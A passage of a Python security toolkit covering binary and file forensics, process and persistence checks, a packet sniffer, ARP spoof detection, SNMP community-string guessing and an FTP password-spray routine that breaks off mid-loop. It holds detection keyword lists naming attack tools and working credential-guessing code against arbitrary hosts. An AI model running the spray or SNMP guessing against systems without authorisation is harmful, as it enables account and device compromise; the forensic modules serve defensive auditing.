    if len(data) > 0:
        freq = {}
        for byte in data:
            freq[byte] = freq.get(byte, 0) + 1
        entropy = -sum((count/len(data)) * math.log2(count/len(data)) for count in freq.values())
        out(f"\n  Entropy: {entropy:.2f} bits/byte", C.CY)
        if entropy > 7.5:
            out(f"  [!] Very high entropy — likely encrypted or compressed", C.R, indent=4)
            Report.add("File Forensics", "entropy", f"{entropy:.2f} (encrypted/compressed)", "high")
        elif entropy > 6.0:
            out(f"  High entropy — possibly compressed", C.Y, indent=4)
        elif entropy < 2.0:
            out(f"  Low entropy — mostly text or empty space", C.W, indent=4)
        else:
            out(f"  Normal entropy", C.G, indent=4)

    # String extraction (printable ASCII)
    if detected_type in ("PE Executable (Windows)", "ELF Executable (Linux)"):
        strings = re.findall(rb'[\x20-\x7e]{6,}', data)
        out(f"\n  Embedded Strings: {len(strings)} found", C.CY)
        suspicious = [s.decode() for s in strings if any(kw in s.decode().lower()
                      for kw in ['password','secret','key','token','admin','root','hack','exploit','backdoor'])]
        if suspicious:
            out(f"  [!] Suspicious strings found:", C.R + C.BOLD, indent=4)
            for s in suspicious[:10]:
                out(f"    → {s}", C.R, indent=6)
                Report.add("File Forensics", "suspicious_string", s, "medium")

    Report.score("File Forensics", 80)

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 18: BINARY / EXE ANALYSIS (Forensics)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_binary_analysis():
    """PE/EXE binary parser — headers, imports, entropy, suspicious indicators"""
    header("MODULE 18 — BINARY / EXE ANALYSIS")
    path = input("  File path: ").strip().strip('"')

    if not os.path.isfile(path):
        out("[!] File not found!", C.R)
        return

    with open(path, 'rb') as f:
        data = f.read()

    out(f"\n  File: {os.path.basename(path)} ({len(data):,} bytes)", C.CY + C.BOLD)

    # PE signature check
    if data[:2] == b'MZ':
        out(f"  Type: Windows PE Executable", C.G)
        try:
            pe_offset = struct.unpack('<I', data[0x3C:0x40])[0]
            if data[pe_offset:pe_offset+4] == b'PE\x00\x00':
                out(f"  PE Signature: Valid", C.G, indent=4)

                # Machine type
                machine = struct.unpack('<H', data[pe_offset+4:pe_offset+6])[0]
                machines = {0x14c:'x86 (32-bit)', 0x8664:'x64 (64-bit)', 0x1c0:'ARM', 0xaa64:'ARM64'}
                out(f"  Architecture: {machines.get(machine, f'Unknown (0x{machine:x})')}", C.W, indent=4)

                # Timestamp
                ts = struct.unpack('<I', data[pe_offset+8:pe_offset+12])[0]
                if ts > 0:
                    try:
                        compile_time = datetime.utcfromtimestamp(ts)
                        out(f"  Compiled: {compile_time.strftime('%Y-%m-%d %H:%M:%S')} UTC", C.W, indent=4)
                        Report.add("Binary", "compiled", compile_time.isoformat())
                    except:
                        pass

                # Number of sections
                num_sections = struct.unpack('<H', data[pe_offset+6:pe_offset+8])[0]
                out(f"  Sections: {num_sections}", C.W, indent=4)

                # Section names
                opt_hdr_size = struct.unpack('<H', data[pe_offset+20:pe_offset+22])[0]
                section_start = pe_offset + 24 + opt_hdr_size
                out(f"  Section Details:", C.CY, indent=4)
                suspicious_sections = []
                for i in range(min(num_sections, 20)):
                    offset = section_start + i * 40
                    if offset + 40 <= len(data):
                        name = data[offset:offset+8].rstrip(b'\x00').decode(errors='ignore')
                        vsize = struct.unpack('<I', data[offset+8:offset+12])[0]
                        rsize = struct.unpack('<I', data[offset+16:offset+20])[0]
                        chars = struct.unpack('<I', data[offset+36:offset+40])[0]
                        executable = bool(chars & 0x20000000)
                        writable = bool(chars & 0x80000000)
                        flags = []
                        if executable: flags.append("EXEC")
                        if writable: flags.append("WRITE")
                        flag_str = f" [{', '.join(flags)}]" if flags else ""
                        color = C.R if (executable and writable) else C.W
                        out(f"    {name:<12} VSize:{vsize:>8} RawSize:{rsize:>8}{flag_str}", color, indent=6)
                        if executable and writable:
                            suspicious_sections.append(name)
                            Report.add("Binary", f"section_{name}", "EXEC+WRITE", "high")

                if suspicious_sections:
                    out(f"  [!] Sections with EXEC+WRITE (potential code injection):", C.R + C.BOLD, indent=4)
                    for s in suspicious_sections:
                        out(f"    → {s}", C.R, indent=6)
            else:
                out(f"  PE Signature: Invalid", C.R, indent=4)
        except Exception as e:
            out(f"  Parse error: {e}", C.Y, indent=4)

    elif data[:4] == b'\x7fELF':
        out(f"  Type: Linux ELF Executable", C.G)
    else:
        out(f"  Type: Not a recognized executable format", C.Y)

    # Entropy per section
    if len(data) > 0:
        freq = {}
        for byte in data:
            freq[byte] = freq.get(byte, 0) + 1
        entropy = -sum((count/len(data)) * math.log2(count/len(data)) for count in freq.values())
        out(f"\n  Overall Entropy: {entropy:.2f} bits/byte", C.CY)
        if entropy > 7.0:
            out(f"  [!] Packed/encrypted — may be obfuscated malware", C.R + C.BOLD, indent=4)
            Report.add("Binary", "entropy", f"{entropy:.2f} (packed)", "high")
        elif entropy > 6.0:
            out(f"  Moderately compressed", C.Y, indent=4)
        else:
            out(f"  Not packed", C.G, indent=4)

    # Suspicious strings
    strings = re.findall(rb'[\x20-\x7e]{5,}', data)
    out(f"\n  String Analysis: {len(strings)} strings extracted", C.CY)
    sus_keywords = ['password','cmd.exe','powershell','keylog','backdoor','trojan',
                    'reverse_shell','mimikatz','metasploit','meterpreter','cobalt',
                    'inject','hook','steal','ransom','encrypt','decrypt','bitcoin']
    found_sus = []
    for s in strings:
        decoded = s.decode(errors='ignore').lower()
        for kw in sus_keywords:
            if kw in decoded:
                found_sus.append(s.decode(errors='ignore')[:60])
                break

    if found_sus:
        out(f"  [!] {len(found_sus)} suspicious strings:", C.R + C.BOLD, indent=4)
        for s in found_sus[:15]:
            out(f"    → {s}", C.R, indent=6)
        Report.add("Binary", "suspicious_strings", str(len(found_sus)), "high")
    else:
        out(f"  No suspicious strings found", C.G, indent=4)

    # Import-like strings (DLL names)
    dlls = [s.decode() for s in strings if re.match(rb'(?i)\w+\.dll$', s)]
    if dlls:
        out(f"\n  Potential DLL Imports ({len(dlls)}):", C.CY, indent=4)
        sus_dlls = ['advapi32','ntdll','user32','ws2_32','wininet','urlmon','shell32']
        for d in dlls[:20]:
            is_sus = d.lower().replace('.dll','') in sus_dlls
            out(f"    {d}{' (networking)' if d.lower() in ('ws2_32.dll','wininet.dll','urlmon.dll') else ''}",
                C.Y if is_sus else C.W, indent=6)

    Report.score("Binary Analysis", 70)

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 19: PROCESS FORENSICS (Forensics)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_process_forensics():
    """Windows process analysis — suspicious detection, service audit"""
    header("MODULE 19 — PROCESS FORENSICS")
    out("Scanning active processes...\n", C.Y)

    try:
        result = subprocess.run(['tasklist', '/fo', 'csv', '/nh'],
                                capture_output=True, text=True, timeout=15)
        lines = result.stdout.strip().split('\n')
        processes = []
        for line in lines:
            parts = line.strip().strip('"').split('","')
            if len(parts) >= 4:
                processes.append({
                    'name': parts[0], 'pid': parts[1],
                    'session': parts[2], 'mem': parts[4] if len(parts) > 4 else '?'
                })

        out(f"  Total processes: {len(processes)}", C.CY)

        # Suspicious process names
        sus_names = ['mimikatz','meterpreter','cobaltstrike','rubeus','nc.exe','ncat',
                     'netcat','nmap','pwdump','lazagne','sharpdump','procdump']
        found_sus = []
        for proc in processes:
            name_lower = proc['name'].lower()
            for sus in sus_names:
                if sus in name_lower:
                    found_sus.append(proc)
                    out(f"  [!] SUSPICIOUS: {proc['name']} (PID:{proc['pid']})", C.R + C.BOLD, indent=4)
                    Report.add("Process", f"sus_{proc['name']}", f"PID {proc['pid']}", "critical")

        # Svchost analysis
        svchosts = [p for p in processes if p['name'].lower() == 'svchost.exe']
        out(f"\n  Svchost instances: {len(svchosts)}", C.CY)
        if len(svchosts) > 12:
            out(f"  [!] Unusually high svchost count — investigate!", C.Y, indent=4)
        elif len(svchosts) < 3:
            out(f"  [!] Unusually low svchost count — possible tampering!", C.Y, indent=4)

        # PowerShell detection
        ps_procs = [p for p in processes if 'powershell' in p['name'].lower() or 'pwsh' in p['name'].lower()]
        if ps_procs:
            out(f"\n  PowerShell processes: {len(ps_procs)}", C.Y, indent=4)
            for p in ps_procs:
                out(f"    → {p['name']} (PID:{p['pid']}) — Memory: {p['mem']}", C.Y, indent=6)
            Report.add("Process", "powershell", f"{len(ps_procs)} instances", "medium")

        # High memory processes
        out(f"\n  Top 10 Memory Consumers:", C.CY)
        mem_procs = []
        for p in processes:
            try:
                mem_kb = int(p['mem'].replace(',','').replace(' K','').replace(' KB','').strip())
                mem_procs.append((p['name'], p['pid'], mem_kb))
            except:
                pass
        mem_procs.sort(key=lambda x: x[2], reverse=True)
        out(f"  {'Process':<25} {'PID':<8} {'Memory':>12}", C.BOLD, indent=4)
        out(f"  {'─'*50}", C.B, indent=4)
        for name, pid, mem in mem_procs[:10]:
            mem_str = f"{mem:,} KB" if mem < 1048576 else f"{mem/1048576:.1f} MB"
            out(f"  {name:<25} {pid:<8} {mem_str:>12}", C.W, indent=4)

        if not found_sus:
            out(f"\n  [+] No known malicious processes detected", C.G + C.BOLD)
        Report.score("Process Forensics", max(0, 100 - len(found_sus) * 25))

    except Exception as e:
        out(f"  [!] Error: {e}", C.R)

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 20: PERSISTENCE ANALYSIS (Forensics)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_persistence():
    """Check for persistence mechanisms — Registry, Startup, Scheduled Tasks, Services"""
    header("MODULE 20 — PERSISTENCE ANALYSIS")

    if sys.platform != 'win32':
        out("[!] This module requires Windows", C.R)
        return

    suspicious_keywords = ['powershell','cmd','wscript','cscript','mshta','regsvr32',
                           'rundll32','certutil','bitsadmin','base64','hidden','bypass',
                           'encoded','download','invoke','iex','webclient']
    found_issues = []

    # 1. Registry Run Keys
    out(f"\n  [1] Registry Auto-Start Keys:", C.CY + C.BOLD)
    import winreg
    reg_paths = [
        (winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", "HKCU Run"),
        (winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\RunOnce", "HKCU RunOnce"),
        (winreg.HKEY_LOCAL_MACHINE, r"Software\Microsoft\Windows\CurrentVersion\Run", "HKLM Run"),
        (winreg.HKEY_LOCAL_MACHINE, r"Software\Microsoft\Windows\CurrentVersion\RunOnce", "HKLM RunOnce"),
    ]

    for hive, path, label in reg_paths:
        try:
            key = winreg.OpenKey(hive, path)
            i = 0
            entries = []
            while True:
                try:
                    name, value, vtype = winreg.EnumValue(key, i)
                    entries.append((name, value))
                    i += 1
                except OSError:
                    break
            winreg.CloseKey(key)

            if entries:
                out(f"  {label} ({len(entries)} entries):", C.W, indent=4)
                for name, value in entries:
                    is_sus = any(kw in value.lower() for kw in suspicious_keywords)
                    color = C.R if is_sus else C.W
                    out(f"    {name}: {value[:80]}", color, indent=6)
                    if is_sus:
                        found_issues.append(f"Registry {label}: {name} → {value[:60]}")
                        Report.add("Persistence", f"reg_{label}_{name}", value[:100], "high")
        except:
            out(f"  {label}: access denied or not found", C.DIM, indent=4)

    # 2. Startup Folders
    out(f"\n  [2] Startup Folders:", C.CY + C.BOLD)
    startup_paths = [
        os.path.expandvars(r"%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup"),
        os.path.expandvars(r"%ProgramData%\Microsoft\Windows\Start Menu\Programs\Startup"),
    ]
    for spath in startup_paths:
        if os.path.isdir(spath):
            files = os.listdir(spath)
            out(f"  {spath}:", C.W, indent=4)
            if files:
                for f in files:
                    is_sus = f.endswith(('.bat','.vbs','.ps1','.js','.wsf'))
                    out(f"    → {f}", C.R if is_sus else C.W, indent=6)
                    if is_sus:
                        found_issues.append(f"Startup script: {f}")
                        Report.add("Persistence", f"startup_{f}", spath, "high")
            else:
                out(f"    (empty)", C.DIM, indent=6)

    # 3. Scheduled Tasks
    out(f"\n  [3] Scheduled Tasks:", C.CY + C.BOLD)
    try:
        result = subprocess.run(['schtasks', '/query', '/fo', 'csv', '/nh'],
                                capture_output=True, text=True, timeout=15)
        tasks = result.stdout.strip().split('\n')
        sus_tasks = []
        for task_line in tasks:
            task_lower = task_line.lower()
            if any(kw in task_lower for kw in suspicious_keywords):
                parts = task_line.split(',')
                task_name = parts[0].strip('"') if parts else task_line[:60]
                sus_tasks.append(task_name)
                out(f"  [!] Suspicious task: {task_name}", C.R, indent=4)
                Report.add("Persistence", f"task_{task_name}", task_line[:100], "high")
                found_issues.append(f"Scheduled Task: {task_name}")

        out(f"  Total tasks: {len(tasks)}", C.W, indent=4)
        out(f"  Suspicious : {len(sus_tasks)}", C.R if sus_tasks else C.G, indent=4)
    except:
        out("  [!] Could not query scheduled tasks", C.Y, indent=4)

    # 4. Suspicious Services
    out(f"\n  [4] Non-Microsoft Services:", C.CY + C.BOLD)
    try:
        result = subprocess.run(['sc', 'query', 'type=', 'service', 'state=', 'all'],
                                capture_output=True, text=True, timeout=10)
        services = re.findall(r'SERVICE_NAME:\s+(\S+)', result.stdout)
        ms_services = [s for s in services if not any(ms in s.lower() for ms in
                       ['wuauserv','bits','dhcp','dnscache','eventlog','lanman','mpssvc',
                        'plugplay','rpcss','samss','schedule','spooler','winmgmt','wsearch'])]
        out(f"  Total services: {len(services)}", C.W, indent=4)
        out(f"  Non-standard  : {len(ms_services)}", C.W, indent=4)
        for svc in ms_services[:15]:
            out(f"    → {svc}", C.W, indent=6)
    except:
        out("  [!] Could not query services", C.Y, indent=4)

    # Summary
    out(f"\n  PERSISTENCE SUMMARY:", C.CY + C.BOLD)
    if found_issues:
        out(f"  [!] {len(found_issues)} suspicious persistence mechanisms found!", C.R + C.BOLD, indent=4)
        for issue in found_issues:
            out(f"    → {issue}", C.R, indent=6)
        Report.score("Persistence", max(0, 100 - len(found_issues) * 15))
    else:
        out(f"  [+] No suspicious persistence mechanisms detected", C.G + C.BOLD, indent=4)
        Report.score("Persistence", 95)

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 21: NETWORK PACKET SNIFFER (Network)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_packet_sniffer():
    """Raw socket packet capture — protocol analysis, traffic statistics"""
    header("MODULE 21 — NETWORK PACKET SNIFFER")
    out("[!] This module requires Administrator privileges", C.Y + C.BOLD)
    out("[!] Captures packets on YOUR network interface only\n", C.Y)

    duration = int(input("  Capture duration in seconds (5-60, default=15): ").strip() or "15")
    duration = max(5, min(60, duration))

    out(f"\n  Starting packet capture for {duration}s...", C.CY + C.BOLD)
    out(f"  Press Ctrl+C to stop early\n", C.DIM)

    packets = []
    proto_stats = {"TCP": 0, "UDP": 0, "ICMP": 0, "OTHER": 0}
    ip_counter = {}
    port_counter = {}
    capture_active = True

    def _sniff():
        nonlocal capture_active
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_IP)
            s.bind(('0.0.0.0', 0))
            s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
            # Windows: enable promiscuous mode
            if sys.platform == 'win32':
                s.ioctl(socket.SIO_RCVALL, socket.RCVALL_ON)
            s.settimeout(2)

            start = time.time()
            while capture_active and (time.time() - start) < duration:
                try:
                    raw, addr = s.recvfrom(65535)
                    if len(raw) < 20:
                        continue

                    # Parse IP header
                    ihl = (raw[0] & 0xF) * 4
                    protocol = raw[9]
                    src_ip = socket.inet_ntoa(raw[12:16])
                    dst_ip = socket.inet_ntoa(raw[16:20])

                    # Protocol
                    if protocol == 6:
                        proto = "TCP"
                        if len(raw) >= ihl + 4:
                            sport = struct.unpack('!H', raw[ihl:ihl+2])[0]
                            dport = struct.unpack('!H', raw[ihl+2:ihl+4])[0]
                            port_counter[dport] = port_counter.get(dport, 0) + 1
                    elif protocol == 17:
                        proto = "UDP"
                        if len(raw) >= ihl + 4:
                            sport = struct.unpack('!H', raw[ihl:ihl+2])[0]
                            dport = struct.unpack('!H', raw[ihl+2:ihl+4])[0]
                            port_counter[dport] = port_counter.get(dport, 0) + 1
                    elif protocol == 1:
                        proto = "ICMP"
                    else:
                        proto = f"PROTO-{protocol}"

                    proto_stats[proto] = proto_stats.get(proto, 0) + 1
                    ip_counter[src_ip] = ip_counter.get(src_ip, 0) + 1
                    ip_counter[dst_ip] = ip_counter.get(dst_ip, 0) + 1
                    packets.append((proto, src_ip, dst_ip, len(raw)))

                except socket.timeout:
                    continue
                except Exception:
                    continue

            if sys.platform == 'win32':
                try:
                    s.ioctl(socket.SIO_RCVALL, socket.RCVALL_OFF)
                except:
                    pass
            s.close()
        except PermissionError:
            out("\n  [!] ACCESS DENIED — Run as Administrator!", C.R + C.BOLD)
        except Exception as e:
            out(f"\n  [!] Sniffer error: {e}", C.R)

    # Run in thread
    t = threading.Thread(target=_sniff, daemon=True)
    t.start()

    # Live stats
    try:
        for sec in range(duration):
            if not t.is_alive():
                break
            time.sleep(1)
            total = sum(proto_stats.values())
            bar = progress_bar(sec + 1, duration)
            print(f"\r  {C.CY}{bar}{C.RESET}  Packets: {C.G}{total}{C.RESET}  "
                  f"TCP:{proto_stats.get('TCP',0)} UDP:{proto_stats.get('UDP',0)} "
                  f"ICMP:{proto_stats.get('ICMP',0)}", end="", flush=True)
    except KeyboardInterrupt:
        capture_active = False
    print()

    capture_active = False
    t.join(timeout=3)

    # Results
    total = len(packets)
    out(f"\n  CAPTURE RESULTS:", C.CY + C.BOLD)
    out(f"  Total packets : {total}", C.W, indent=4)
    out(f"  Duration      : {duration}s", C.W, indent=4)
    out(f"  Rate          : {total/duration:.1f} pkt/s", C.W, indent=4)

    out(f"\n  Protocol Breakdown:", C.CY)
    for proto, count in sorted(proto_stats.items(), key=lambda x: x[1], reverse=True):
        if count > 0:
            pct = count / total * 100 if total else 0
            bar_len = int(20 * pct / 100)
            out(f"  {proto:<8} {'█' * bar_len}{'░' * (20-bar_len)} {count:>6} ({pct:.1f}%)", C.W, indent=4)

    out(f"\n  Top 10 IPs:", C.CY)
    top_ips = sorted(ip_counter.items(), key=lambda x: x[1], reverse=True)[:10]
    for ip, count in top_ips:
        out(f"  {ip:<20} {count:>6} packets", C.W, indent=4)
        Report.add("Packet Sniffer", f"ip_{ip}", f"{count} packets")

    out(f"\n  Top 10 Destination Ports:", C.CY)
    top_ports = sorted(port_counter.items(), key=lambda x: x[1], reverse=True)[:10]
    port_names = {80:"HTTP",443:"HTTPS",53:"DNS",22:"SSH",21:"FTP",25:"SMTP",
                  3389:"RDP",445:"SMB",8080:"Proxy",53:"DNS",110:"POP3",143:"IMAP"}
    for port, count in top_ports:
        svc = port_names.get(port, "")
        out(f"  Port {port:<6} {svc:<12} {count:>6} packets", C.W, indent=4)
        if port in (23, 21, 110, 143, 25):
            out(f"    [!] Plaintext protocol detected!", C.R, indent=6)
            Report.add("Packet Sniffer", f"plaintext_port_{port}", svc, "high")

    # Anomaly detection
    out(f"\n  Anomaly Check:", C.CY)
    if proto_stats.get('ICMP', 0) > total * 0.3 and total > 10:
        out(f"  [!] High ICMP ratio — possible ping flood/scan", C.R + C.BOLD, indent=4)
        Report.add("Packet Sniffer", "anomaly", "High ICMP traffic", "high")
    if any(c > total * 0.5 for _, c in ip_counter.items()) and total > 20:
        out(f"  [!] Single IP dominates traffic — possible scan/flood", C.Y, indent=4)

    Report.score("Packet Sniffer", min(total, 100))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 22: ARP SPOOF DETECTION (Network)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_arp_detect():
    """ARP table analysis — detect MITM attacks, duplicate MACs, gateway spoofing"""
    header("MODULE 22 — ARP SPOOF DETECTION")
    out("Analyzing ARP table for MITM indicators...\n", C.Y)

    # Get ARP table
    try:
        if sys.platform == 'win32':
            result = subprocess.run(['arp', '-a'], capture_output=True, text=True, timeout=10)
        else:
            result = subprocess.run(['arp', '-n'], capture_output=True, text=True, timeout=10)

        arp_lines = result.stdout.strip().split('\n')
        entries = []
        mac_map = {}  # MAC -> list of IPs

        for line in arp_lines:
            # Parse: IP  MAC  Type
            match = re.search(r'(\d+\.\d+\.\d+\.\d+)\s+([\da-fA-F:.-]{17})', line)
            if match:
                ip = match.group(1)
                mac = match.group(2).lower().replace('-', ':')
                entries.append((ip, mac))
                if mac not in mac_map:
                    mac_map[mac] = []
                mac_map[mac].append(ip)

        out(f"  ARP entries found: {len(entries)}", C.CY)
        out(f"  Unique MACs     : {len(mac_map)}\n", C.CY)

        # Display table
        out(f"  {'IP':<20} {'MAC':<22} {'Status'}", C.BOLD, indent=4)
        out(f"  {'─'*60}", C.B, indent=4)

        # Get gateway IP
        gateway_ip = None
        try:
            if sys.platform == 'win32':
                gw = subprocess.run(['ipconfig'], capture_output=True, text=True, timeout=5)
                gw_match = re.search(r'Default Gateway.*?(\d+\.\d+\.\d+\.\d+)', gw.stdout)
                if gw_match:
                    gateway_ip = gw_match.group(1)
        except:
            pass

        suspicious = []
        for ip, mac in entries:
            status = ""
            color = C.G

            # Check if MAC is associated with multiple IPs (potential spoof)
            if len(mac_map.get(mac, [])) > 3 and not mac.startswith('ff:'):
                status = "DUPLICATE MAC!"
                color = C.R + C.BOLD
                suspicious.append(f"MAC {mac} → {len(mac_map[mac])} IPs")
                Report.add("ARP", f"dup_mac_{mac}", f"{len(mac_map[mac])} IPs share this MAC", "high")

            # Check gateway
            if ip == gateway_ip:
                status += " [GATEWAY]"
                out(f"  {ip:<20} {mac:<22} {status}", C.CY + C.BOLD, indent=4)
                Report.add("ARP", "gateway", f"{ip} → {mac}")
                continue

            # Known vendor MAC prefixes
            vendor = ""
            mac_prefix = mac[:8]
            vendors = {
                '00:50:56': 'VMware', '00:0c:29': 'VMware', '08:00:27': 'VirtualBox',
                '3c:22:fb': 'Apple', 'dc:a6:32': 'Raspberry Pi', 'b8:27:eb': 'Raspberry Pi',
                '52:54:00': 'QEMU/KVM', '00:15:5d': 'Hyper-V'
            }
            vendor = vendors.get(mac_prefix, "")
            if vendor:
                status += f" ({vendor})"

            out(f"  {ip:<20} {mac:<22} {status}", color, indent=4)

        # MITM checks
        out(f"\n  MITM Detection:", C.CY + C.BOLD)

        # Check 1: Gateway MAC duplication
        if gateway_ip:
            gw_mac = None
            for ip, mac in entries:
                if ip == gateway_ip:
                    gw_mac = mac
                    break
            if gw_mac:
                for ip, mac in entries:
                    if mac == gw_mac and ip != gateway_ip:
                        out(f"  [!!!] CRITICAL: Gateway MAC ({gw_mac}) also on {ip}!", C.R + C.BOLD, indent=4)
                        out(f"        Possible ARP spoofing / MITM attack!", C.R + C.BOLD, indent=4)
                        suspicious.append(f"MITM: Gateway MAC on {ip}")
                        Report.add("ARP", "mitm_gateway", f"Gateway MAC on {ip}", "critical")

        # Check 2: Multiple IPs same MAC
        for mac, ips in mac_map.items():
            if len(ips) > 5:
                out(f"  [!] MAC {mac} has {len(ips)} IPs — possible ARP poisoning", C.R, indent=4)
                suspicious.append(f"ARP poison: {mac} → {len(ips)} IPs")

        # Check 3: Unicast responses for broadcast
        out(f"\n  Network Health:", C.CY)
        if not suspicious:
            out(f"  [+] No ARP anomalies detected — network appears clean", C.G + C.BOLD, indent=4)
            Report.score("ARP Detection", 95)
        else:
            out(f"  [!] {len(suspicious)} suspicious findings:", C.R + C.BOLD, indent=4)
            for s in suspicious:
                out(f"    → {s}", C.R, indent=6)
            Report.score("ARP Detection", max(0, 100 - len(suspicious) * 20))

    except Exception as e:
        out(f"  [!] Error: {e}", C.R)

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 23: SNMP ENUMERATION (Network)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_snmp_enum():
    """Check for default SNMP community strings and enumerate device info"""
    header("MODULE 23 — SNMP ENUMERATION")
    target = input("  Target IP: ").strip()
    if not target:
        return

    out(f"Checking SNMP on {target}...\n", C.Y)

    community_strings = ['public', 'private', 'community', 'snmp', 'admin',
                         'default', 'test', 'monitor', 'read', 'write',
                         'cisco', 'manager', 'secret', 'password', 'access']

    found_communities = []
    port_open = False

    # Check if SNMP port (161) is open
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(3)
        # Send minimal SNMPv1 GET request
        # OID: 1.3.6.1.2.1.1.1.0 (sysDescr)
        for community in community_strings:
            try:
                # Build SNMP GET request (simplified)
                oid = b'\x06\x08\x2b\x06\x01\x02\x01\x01\x01\x00'
                varbind = b'\x30' + bytes([len(oid) + 2]) + oid + b'\x05\x00'
                varbind_list = b'\x30' + bytes([len(varbind)]) + varbind

                pdu = (b'\xa0' + bytes([len(varbind_list) + 8]) +
                       b'\x02\x01\x01' +  # request-id
                       b'\x02\x01\x00' +  # error
                       b'\x02\x01\x00' +  # error-index
                       varbind_list)

                comm_bytes = community.encode()
                message = (b'\x30' + bytes([len(pdu) + len(comm_bytes) + 11]) +
                           b'\x02\x01\x00' +  # version SNMPv1
                           b'\x04' + bytes([len(comm_bytes)]) + comm_bytes +
                           pdu)

                s.sendto(message, (target, 161))
                try:
                    data, addr = s.recvfrom(4096)
                    if len(data) > 10:
                        port_open = True
                        found_communities.append(community)
                        out(f"  [!] Community string '{community}' — ACCEPTED!", C.R + C.BOLD, indent=4)
                        Report.add("SNMP", f"community_{community}", "valid", "critical" if community in ('public','private') else "high")
                except socket.timeout:
                    pass
            except Exception:
                pass
        s.close()
    except Exception as e:
        out(f"  [!] UDP socket error: {e}", C.R)

    if not port_open:
        out(f"  [+] SNMP port 161 not responding — service may be disabled", C.G)
        Report.score("SNMP", 95)
    else:
        out(f"\n  SNMP Enumeration Results:", C.CY + C.BOLD)
        out(f"  Valid community strings: {len(found_communities)}", C.R, indent=4)
        for cs in found_communities:
            sev = "CRITICAL" if cs in ('public','private','admin') else "HIGH"
            out(f"    → '{cs}' [{sev}]", C.R, indent=6)

        out(f"\n  Risk Assessment:", C.CY)
        if 'public' in found_communities or 'private' in found_communities:
            out(f"  [!] DEFAULT community strings active!", C.R + C.BOLD, indent=4)
            out(f"      Attacker can read/write device configuration!", C.R, indent=4)
            out(f"      SNMP can expose: hostname, interfaces, routes, ARP table,", C.Y, indent=4)
            out(f"      running processes, installed software, uptime", C.Y, indent=4)
            Report.score("SNMP", 10)
        else:
            out(f"  [!] Custom community strings found — still a risk", C.Y, indent=4)
            Report.score("SNMP", 40)

        out(f"\n  Remediation:", C.CY)
        out(f"  1. Disable SNMP if not needed", C.W, indent=4)
        out(f"  2. Use SNMPv3 with authentication + encryption", C.W, indent=4)
        out(f"  3. Change default community strings immediately", C.W, indent=4)
        out(f"  4. Restrict SNMP access by IP (ACL)", C.W, indent=4)

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 24: PASSWORD SPRAY ATTACK (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_password_spray():
    """Simulate password spray against multiple targets (educational demo)"""
    header("MODULE 24 — PASSWORD SPRAY SIMULATION")
    out("[!] Educational demo — shows how password spray attacks work", C.Y + C.BOLD)
    out("[!] Tests against YOUR OWN accounts only!\n", C.Y)

    out("[1] SMTP Spray (port 587)", C.W)
    out("[2] FTP Spray (port 21)", C.W)
    out("[3] SSH Spray (port 22) — banner check only", C.W)
    out("[4] HTTP Basic Auth Spray", C.W)

    choice = input("\n  Choice: ").strip()
    target = input("  Target host: ").strip()
    if not target:
        return

    usernames_input = input("  Usernames (comma-separated): ").strip()
    usernames = [u.strip() for u in usernames_input.split(',') if u.strip()]
    if not usernames:
        out("  [!] No usernames provided", C.R)
        return

    spray_passwords = [
        'Password1!', 'Welcome1', 'Company123', 'Summer2024!',
        'Winter2024!', 'Admin123!', 'P@ssw0rd', 'Changeme1!',
        'January2024!', 'Qwerty123!', 'Letmein1!'
    ]

    out(f"\n  Target   : {target}", C.CY)
    out(f"  Users    : {len(usernames)}", C.W)
    out(f"  Passwords: {len(spray_passwords)}", C.W)
    out(f"  Total attempts: {len(usernames) * len(spray_passwords)}\n", C.Y)

    success_count = 0
    fail_count = 0
    results = []

    for pwd in spray_passwords:
        for user in usernames:
            try:
                if choice == '2':  # FTP
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(5)
                    s.connect((target, 21))
                    banner = s.recv(1024).decode(errors='ignore')
                    s.send(f"USER {user}\r\n".encode())
                    s.recv(1024)
                    s.send(f"PASS {pwd}\r\n".encode())
                    resp = s.recv(1024).decode(errors='ignore')
                    s.close()
                    if '230' in resp:
                        out(f"  [!!!] SUCCESS: {user}:{pwd}", C.R + C.BOLD, indent=4)
                        results.append((user, pwd, "SUCCESS"))
                        success_count += 1
                        Report.add("Password Spray", f"success_{user}", pwd, "critical")
                    else:
                        fail_count += 1

